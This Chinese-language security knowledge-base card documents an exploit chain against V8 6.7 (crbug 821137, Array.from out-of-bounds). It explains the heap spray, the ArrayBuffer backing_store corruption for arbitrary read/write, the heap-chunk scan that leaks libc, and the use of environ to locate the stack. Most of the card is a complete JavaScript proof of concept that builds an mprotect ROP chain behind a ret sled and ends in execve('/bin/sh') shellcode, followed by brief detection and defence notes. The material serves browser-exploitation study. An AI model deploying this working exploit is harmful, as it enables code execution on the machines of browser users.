---
id: binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop
title: V8 Array.from 越界数组全链：喷射 ArrayBuffer/对象按 Smi 标记定位→改 BackingStore 任意读写→堆 chunk 扫描找 main_arena 泄 libc→environ 取栈→0x100 个 ret 栈喷 + mprotect ROP 执行 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-array-from-oob-spray-arraybuffer-backingstore-heap-scan-libc-environ-ret-sled-rop
tags:
- v8
- browser
- chrome
- array-from
- oob
- arraybuffer
- backing-store
- arbitrary-read-write
- libc
- environ
- rop
- mprotect
- shellcode
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T01:37:00+08:00'
  notes: 已对照原文与 18 张图核对：V8 6.7 release d8 完整 EXP 与原文一致——末轮 oobArray.length=1 + 喷射 100 个 ArrayBuffer(0x1234)/{a:0x4321,b:0x9999}、Smi 标记 0x123400000000/0x432100000000 与回写 0x121200000000/0x1212/0x567800000000、gdb 截图确认被改 length 的 ArrayBuffer 与属性被改的 JS 对象、arbitraryRW 改 backing_store 任意读写、heap_addr=read(buf_offset+1)-0x10、chunk 扫描 fd/bk 高字节 0x7f 得 main_arena+88 减 0x3c4000、environ 0x3C6F38 取栈、leak_obj(shellcode)+0x68、gadget 0x21102/0x202e8/0x1b92/0x101770/0x7EF0D 与 mprotect ROP、0x100 个 ret 栈喷、运行输出及 ls/whoami 得 shell 的截图均与原文一致；原文注明 V8 6.7 JIT 代码不可写故走 ROP，test() 无用函数 JIT 稳定栈位置为原文观察，卡内已如实标注为经验/未解释条件。dedup 重跑 top 均 related（最高 0.9259/0.9245/0.8733），dedup_review 理由成立；无 sources 字段、domain=binary 与 path 首段一致、无比赛名。V8 6.7 仅为目标环境版本，已 --clear 不设 affected_versions。未验证点：未在本机复跑 EXP。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop/
draft: false
kb_aliases:
- V8 Array.from 完整利用
- V8 6.7 Array.from OOB exp
- ArrayBuffer 喷射定位
- 堆 chunk 扫描 libc
- environ 取栈
- ret 栈喷
- mprotect ROP shellcode
- V8 越界 ArrayBuffer backing store
- V8 6.7 任意读写
---

## 一句话结论

在 V8 6.7（Ubuntu 16.04 x64，release d8）上把 `Array.from` 的 length 越界（crbug 821137，见 [[binary-pwn-browser-v8-array-from-mutated-length-generatesetlength-oob]]）变为可用的任意读写：末轮把 `oobArray.length` 改成 1 后喷射 100 个 `ArrayBuffer(0x1234)` 与 100 个 `{a:0x4321,b:0x9999}`，用 Smi 标记（`0x123400000000`/`0x432100000000`）在越界槽里定位它们并回写标记（`0x121200000000`/`0x5678`）确认可控对象；覆写相邻 ArrayBuffer 的 `backing_store` 指针得任意读写；从堆地址按 chunk 遍历扫描 `fd/bk` 高字节 `0x7f` 的 libc 指针得 `main_arena+88` → libc 基址（`-0x3c4000`）；读 `environ` 得栈地址；把 mprotect ROP 链铺在栈顶附近并向下喷 0x100 个 `ret` 触发返回链滑动 → `mprotect(shell_addr,4096,7)` 后跳入 Uint8Array 里的 shellcode。V8 6.7 的 JIT 代码页已不可写，所以必须走 ROP。

## 原理

- **OOB 原语**：`Array.from.call(function(){return oobArray}, iterable)` 中迭代器最后一轮执行 `oobArray.length = 1`，迭代结束 `GenerateSetLength` 把 `length` 写成迭代次数（约 8224）而 backing store 只有 1 槽 →`oobArray` 成为能越界读写相邻堆对象的 `PACKED_DOUBLE_ELEMENTS` 数组（本卡用 `var oobArray = [1.1]`）。末轮必须写成 `1` 不能写 `0`：长度 0 可能触发对象回收。
- **堆喷射 + Smi 标记定位**：在 `next()` 的最后一轮里（此时 length 刚被设小、还未被 `GenerateSetLength` 覆盖）`for (let i = 0; i < 100; i++) { bufs.push(new ArrayBuffer(0x1234)); objs.push({'a':0x4321,'b':0x9999}); }`。随后用越界 double 视图扫描 `oobArray[i]`：
  - V8 64 位无指针压缩时 Smi `v` 存为 `v << 32`，故 ArrayBuffer 的 length 字段 0x1234 读出来是 `0x123400000000`，对象的 `a` 属性 0x4321 读出来是 `0x432100000000`。
  - 命中后写回标记：`oobArray[i] = mem.u2d(0x121200000000)`（Smi 0x1212 的 length 字段）且 `oobArray[i+3] = mem.u2d(0x1212)`（文章注：该版本有「两处保存 length 值」，第二处是原始整数），`oobArray[i] = mem.u2d(0x567800000000)` 改对象 `a`。
  - 再遍历 `bufs[i].byteLength === 0x1212` 与 `objs[i].a === 0x5678`，即可知道哪个 ArrayBuffer / JS 对象在越界数组的哪个下标——得到可控 `buf_offset`、`obj_offset` 及对应喷射数组下标。
- **任意读写**：V8 6.7 的 ArrayBuffer 在越界视图里布局为 `[byte_length ...][backing_store 指针][与 backing_store 同值的 BitField 指针]`。把 `oobArray[buf_offset+1]` 和 `oobArray[buf_offset+2]` 都写成目标地址 `addr`，然后用 `new Float64Array(bufs[buf_idx], 0, 0x10)` 读/写该地址（`tmp[0]` 用 `mem.d2u` 取 64 位；写用 `tmp.set([mem.u2d(val)])`）。`d2u/u2d` 用 8 字节 ArrayBuffer 上的 `Float64Array` 与两个 `Uint32Array` 拼 32 位高低字实现（64 位 V8 没有 Uint64Array）。
- **addrof**：`objs[obj_idx].a = obj; return mem.d2u(oobArray[obj_offset]) - 1`——对象 `a` 是 in-object 属性，越界槽里读到的就是目标对象带标记位的 64 位指针，减 1 得地址。可用于泄露 shellcode 所在 TypedArray 的 backing store 地址。
- **堆地址**：`heap_addr = mem.d2u(oobArray[buf_offset + 1]) - 0x10`（BackingStore 指针减 0x10 得到堆块地址）。
- **libc 泄露（堆 chunk 扫描）**：从 `heap_addr` 开始按 glibc chunk 结构遍历：`size = read(curr+8)`、`prev_size = read(curr)`；当 `size != 0 && size % 2 == 0 && prev_size <= 0x3f0` 时，向上找 `tmp_ptr = curr - prev_size`，读 `fd = read(tmp_ptr+0x10)`、`bk = read(tmp_ptr+0x18)`，若其中某个值的高字节为 `0x7f`（`parseInt(v / 0x10000000000) === 0x7f`）则认为是 libc 指针（`&main_arena+88`）；`size < 0x20` 则停止。得到 `libc_base = floor((leaked - 0x3c4000) / 0x1000) * 0x1000`（偏移随 libc 版本；原文为 Ubuntu 16.04 的 libc）。
- **栈地址**：libc 全局变量 `environ`（`libc_base + 0x3C6F38`）指向环境变量区（栈上高地址），任意读一次即得栈地址；使用时减一些避免改写高地址环境变量导致 abort。
- **shellcode 地址**：`let shellcode = new Uint8Array(2048)` 写入 execve("/bin/sh") 的 27 字节 shellcode；`shell_addr = arw.read(arw.leak_obj(shellcode) + 0x68)`（该版本 JSTypedArray 的 data pointer 在 +0x68）。
- **ROP + ret 栈喷**：libc 内 gadget 偏移（Ubuntu 16.04 libc）：`pop rdi` 0x21102、`pop rsi` 0x202e8、`pop rdx` 0x1b92、`mprotect` 0x101770、`ret` 0x7EF0D。链：`[pop_rdi, page_align(shell_addr), pop_rsi, 4096, pop_rdx, 7, mprotect, shell_addr]`。把链写在 `stack_addr - 8*(rop.length+1)` 起的栈上，然后向下连续写 0x100 个 `ret` 地址——「栈喷」：只要程序某个栈上的返回地址被压到喷出的 ret 上，就会沿 ret 滑到高地址的 ROP 链，执行 `mprotect(shell_addr&~0xfff, 4096, 7)` 后跳入 shell（原文 `done` 后 `ls`/`whoami` 得 shell）。0x100 这个次数是实验出来的，文章还观察到需要一个无用 `test()` 函数并 JIT 调 1000 次才能保证栈位置落在喷射范围（未完全解释的稳定性条件）。
- **为什么不用 JIT 页**：V8 6.7 起 function 的 code 不再可写（JIT 页非 RWX），没法直接把 shellcode 写进 JIT 代码页；文中注释里也保留了 `malloc_hook → one_gadget` 的备选路线（0x3c4b10/0x4526a）。
- **为什么 ret 栈喷能接管控制流**：栈上存在大量由函数调用留下的返回地址；把 `ret` gadget 地址密集写到泄露栈地址以下的连续区域，一旦程序 return 到被覆盖的槽就连续 `ret` 滑进高地址的 mprotect 链。

## 触发条件

- V8 6.7 一代带 Array.from length 越界缺陷（crbug 821137），Ubuntu 16.04 x64，64 位无指针压缩，release d8（用 debug d8 跑 exp 会因 Debug 检查崩溃）。
- 已能把 `Array.from` 越界数组做出来（见根因卡），且能稳定读写相邻堆内存。
- 目标 libc 版本可知：`main_arena+88` 偏移 0x3c4000、`environ` 0x3C6F38、各 gadget 及 mprotect 偏移；shellcode 地址可经 `leak_obj` 读出。
- JIT 代码页不可写（6.7 之后），或不想用 wasm。
- 栈喷需要程序执行流在喷射之后发生 return（原文用一个 JIT 编译过的无用函数影响栈位置，使 rsp 落在喷射区）。

## 利用步骤

1. 构造越界数组：`oobArray = [1.1]`；`Array.from.call(function(){return oobArray}, iterable)`，`next()` 在 `counter > 1028*8` 时执行 `oobArray.length = 1` 并在同一回调里喷射 100 个 `new ArrayBuffer(0x1234)` 与 100 个 `{'a':0x4321,'b':0x9999}`，返回 `done:true`。
2. 扫描 `oobArray[i]`（`mem.d2u`）查 `0x123400000000` → 记 `buf_offset`，写 `oobArray[i]=u2d(0x121200000000)`、`oobArray[i+3]=u2d(0x1212)`；查 `0x432100000000` → 记 `obj_offset`，写 `oobArray[i]=u2d(0x567800000000)`。
3. 在 `bufs`/`objs` 里找 `byteLength === 0x1212`、`a === 0x5678` 的元素下标，得到 `buf_idx`、`obj_idx`。
4. 实现 `arbitraryRW`：`read(addr)/write(addr,val)` 通过改写 `oobArray[buf_offset+1]` 与 `[buf_offset+2]` 为 addr，再用 `new Float64Array(bufs[buf_idx],0,0x10)` 读写；`leak_obj(obj)` 把 `obj` 赋给 `objs[obj_idx].a` 后读 `oobArray[obj_offset]` 减 1。
5. `heap_addr = d2u(oobArray[buf_offset+1]) - 0x10`。
6. 从 `heap_addr` 遍历 chunk：按 `size`（+8）与 `prev_size`（+0）走，命中 `fd/bk` 高字节 0x7f → `searched`，算 `libc_base = (searched - 0x3c4000) & ~0xfff`。
7. 读 `environ = libc_base + 0x3C6F38` → `stack_addr`。
8. 在 `Uint8Array(2048)` 中写入 execve("/bin/sh") shellcode，`shell_addr = arw.read(arw.leak_obj(shellcode) + 0x68)`。
9. 拼 ROP 链（pop rdi/rsi/rdx + mprotect + shell_addr），写在 `stack_addr - 8*(rop.length+1)`；再往低地址连续写 0x100 个 `ret`（`retn = libc_base + 0x7EF0D`）。
10. 程序 return 落入 ret 链 → mprotect 改 shell 页为 RWX → 执行 shellcode 得 shell。

## PoC

```javascript
class Memory {
  constructor(){ this.buf=new ArrayBuffer(8); this.f64=new Float64Array(this.buf);
    this.u32=new Uint32Array(this.buf); }
  d2u(v){ this.f64[0]=v; let t=Array.from(this.u32); return t[1]*0x100000000+t[0]; }
  u2d(v){ let t=[parseInt(v%0x100000000), parseInt((v-parseInt(v%0x100000000))/0x100000000)];
    this.u32.set(t); return this.f64[0]; }
}
var mem = new Memory();
var bufs = [], objs = [], oobArray = [1.1], maxSize = 1028*8;

Array.from.call(function(){ return oobArray; }, {[Symbol.iterator]: _ => ({
  counter: 0,
  next() {
    let result = 1.1; this.counter++;
    if (this.counter > maxSize) {
      oobArray.length = 1;                       // 缩小 backing store
      for (let i = 0; i < 100; i++) {            // 喷射相邻堆
        bufs.push(new ArrayBuffer(0x1234));
        objs.push({'a': 0x4321, 'b': 0x9999});
      }
      return {done: true};
    }
    return {value: result, done: false};
  }
})});

let buf_offset=0, obj_offset;
for (let i=0;i<maxSize;i++){
  if (mem.d2u(oobArray[i]) === 0x123400000000) {
    buf_offset = i; oobArray[i] = mem.u2d(0x121200000000); oobArray[i+3] = mem.u2d(0x1212); break; }
}
for (let i=0;i<maxSize;i++){
  if (mem.d2u(oobArray[i]) === 0x432100000000) {
    obj_offset = i; oobArray[i] = mem.u2d(0x567800000000); break; }
}
let buf_idx = bufs.findIndex(b => b.byteLength === 0x1212);
let obj_idx = objs.findIndex(o => o.a === 0x5678);

var heap_addr = mem.d2u(oobArray[buf_offset + 1]) - 0x10;

class ARW {
  read(addr){ oobArray[buf_offset+1]=mem.u2d(addr); oobArray[buf_offset+2]=mem.u2d(addr);
    return mem.d2u(new Float64Array(bufs[buf_idx],0,0x10)[0]); }
  write(addr,val){ oobArray[buf_offset+1]=mem.u2d(addr); oobArray[buf_offset+2]=mem.u2d(addr);
    new Float64Array(bufs[buf_idx],0,0x10).set([mem.u2d(val)]); }
  leak_obj(obj){ objs[obj_idx].a=obj; return mem.d2u(oobArray[obj_offset]) - 1; }
}
var arw = new ARW();

// 堆 chunk 扫描找 libc（main_arena+88），offset 依赖 libc 版本
let curr_chunk = heap_addr, searched = 0;
for (let i = 0; i < 0x5000; i++) {
  let size = arw.read(curr_chunk + 8), prev_size = arw.read(curr_chunk);
  if (size !== 0 && size % 2 === 0 && prev_size <= 0x3f0) {
    let p = curr_chunk - prev_size;
    let fd = arw.read(p + 0x10), bk = arw.read(p + 0x18);
    if (parseInt(fd/0x10000000000) === 0x7f) { searched = fd; break; }
    if (parseInt(bk/0x10000000000) === 0x7f) { searched = bk; break; }
  } else if (size < 0x20) break;
  curr_chunk += parseInt(size / 8) * 8;
}
let libc_base = parseInt((searched - 0x3c4000) / 0x1000) * 0x1000;
let stack_addr = arw.read(libc_base + 0x3C6F38);   // libc environ

let sc = [0x31,0xc0,0x48,0xbb,0xd1,0x9d,0x96,0x91,0xd0,0x8c,0x97,0xff,0x48,0xf7,0xdb,
          0x53,0x54,0x5f,0x99,0x52,0x57,0x54,0x5e,0xb0,0x3b,0x0f,0x05];
let shellcode = new Uint8Array(2048);
for (let i = 0; i < sc.length; i++) shellcode[i] = sc[i];
let shell_addr = arw.read(arw.leak_obj(shellcode) + 0x68);

let retn     = 0x7EF0D + libc_base;
let pop_rdi  = 0x21102 + libc_base;
let pop_rsi  = 0x202E8 + libc_base;
let pop_rdx  = 0x1B92  + libc_base;
let mprotect = 0x101770 + libc_base;
let rop = [pop_rdi, parseInt(shell_addr/0x1000)*0x1000, pop_rsi, 4096,
           pop_rdx, 7, mprotect, shell_addr];

let rop_start = stack_addr - 8 * (rop.length + 1);
for (let i = 0; i < rop.length; i++) arw.write(rop_start + 8*i, rop[i]);
for (let i = 0; i < 0x100; i++) { rop_start -= 8; arw.write(rop_start, retn); }  // 栈喷
```

行尾 run 输出：`buf_offset`/`obj_offset` → `found controllable buf/obj idx` → `heap_addr` → `searched libc_base` → `stack_addr` → `shell_addr` → `done`，随后得到 shell（原文 `ls`/`whoami` 成功）。

## 变体与关联

- **前提漏洞**：[[binary-pwn-browser-v8-array-from-mutated-length-generatesetlength-oob]]（crbug 821137 根因与最小 POC）。
- **同链后半段对照**：[[binary-pwn-browser-v8-arb-rw-libc-environ-stack-rop-mprotect-shellcode]]——同样用 `environ` 取栈 + 栈上 ROP mprotect + shellcode，但那条线路的 libc 来自 `printf@got`、触发靠 `add rsp 0x78` 跳过易失槽的 skip gadget；本卡是「堆 chunk 扫描 fd/bk 泄 main_arena」+「向下喷 0x100 个 ret 等返回地址落入」的栈喷手法。二者可互为替代。
- **同链前半段对照**：[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]——同样从 OOB double 数组 → ArrayBuffer `backing_store` 任意读写，但该卡在 V8 6.2（JIT 页 RWX）直接改 `JSFunction+0x38` 写 shellcode；本卡在 V8 6.7 JIT 已不可写，必须 ROP mprotect。
- **addrof 手法**：把目标对象赋给相邻对象的 in-object 属性（`objs[idx].a = obj`）再通过越界 double 视图读出——与 [[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]] 等 fakeobj/addrof 卡互补。
- **堆扫描泄 libc 的边界**：以泄露的堆地址为起点、平均只扫了一半堆内存，可能找不到（原文 `Not found`）；可换用 printf GOT、unsorted bin fd/bk、或遍历更多堆。
- **稳定性坑**：`next()` 里 `oobArray.length` 不能写 0（回收风险，写 1）；栈喷次数 0x100 是经验值；原文发现去掉一个 JIT 编译的无用函数 `test()` 后 rsp 离泄露栈地址太远喷不到——栈喷路线依赖运行时栈布局，需现场调试。

## 检测与防御

- **检测（渲染进程/浏览器）**：页面脚本出现 `Array.from.call` 且 receiver 返回已存在数组、`Symbol.iterator` 的 `next()` 中修改该数组 `length`；同一页面大量 `new ArrayBuffer(0x1234)` 喷射；密集的 `Uint32Array/Float64Array` 8 字节转换读写；对 `environ` 地址的读取；对栈区连续 8 字节写入 gadget 地址（ret 链）；`mprotect` 对堆页授予 W+X 后跳入非文件映射。
- **防御**：升级到修复版本（`GenerateSetLength` 的 `SmiNotEqual` 修法）；V8 启用指针压缩、W^X、沙箱（`--sandbox`/CGroups/`seccomp-bpf`），使「任意读写」难以直接转换为任意代码执行；限制渲染进程可用的 syscall（seccomp 禁止 mprotect 授予 PROT_EXEC）；`environ` 等 libc 全局量不要泄露到可读范围（ASLR/只读重定位等）。
- **植入/调试信号**：d8 调试中 `%DebugPrint` 显示 `length` 与 `elements` 长度不一致；调试版会触发 `fixed-array-inl.h` 的 `index < this->length()` 断言。
